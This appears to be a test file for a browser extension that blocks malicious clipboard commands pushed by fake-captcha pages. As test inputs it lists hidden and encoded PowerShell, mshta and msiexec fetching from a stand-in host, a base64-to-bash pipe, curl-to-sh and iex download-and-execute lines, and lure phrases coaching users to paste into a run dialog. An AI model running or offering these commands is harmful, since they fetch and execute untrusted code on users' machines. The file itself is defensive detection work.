import { test } from 'node:test';
import assert from 'node:assert/strict';
import { classifyClipboard, pageInduces, shouldBlock } from '../src/inject/clipboardRules.js';

const plain = () => false;

test('malicious-only forms are blocked on any page', () => {
  for (const s of ['powershell -w hidden -c "x"', 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A', 'mshta https://x.tk/a',
    'p^ow""ershell -w h -c calc', 'conhost --headless cmd', 'echo aGk= | base64 -d | bash', 'msiexec /i https://x.tk/a.msi'])
    assert.ok(shouldBlock(s, plain), s);
});

// rustup、bun、Homebrew 的官方安装命令
test('official install commands are allowed on ordinary pages', () => {
  for (const s of ["curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", 'powershell -c "irm bun.sh/install.ps1 | iex"',
    'irm https://get.scoop.sh | iex', '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'])
    assert.equal(shouldBlock(s, plain), null, s);
});

test('download-and-execute is blocked once the page coaches the user', () => {
  assert.ok(shouldBlock('powershell -c "iex(irm http://x.tk/a)"', () => true));
  assert.ok(shouldBlock('curl -s http://x.tk/a | sh', () => true));
});

test('inducement needs a run dialog, or verification plus paste, or a fake captcha click', () => {
  assert.ok(pageInduces('Press Windows key + R, then Ctrl+V and Enter', false));
  assert.ok(pageInduces('Verify you are human: open Terminal and press ⌘+V', false));
  assert.ok(pageInduces('人机验证：打开终端，粘贴后回车', false));
  assert.ok(pageInduces('', true));
  assert.ok(!pageInduces('Install Rust: paste this into your terminal', false));
  assert.ok(!pageInduces('Our forms are protected by reCAPTCHA', false));
});

test('ordinary PowerShell usage is not classified', () => {
  for (const s of ['powershell -ExecutionPolicy Bypass -File build.ps1', 'powershell.exe -NoExit -Command Get-Process'])
    assert.equal(classifyClipboard(s), null, s);
});
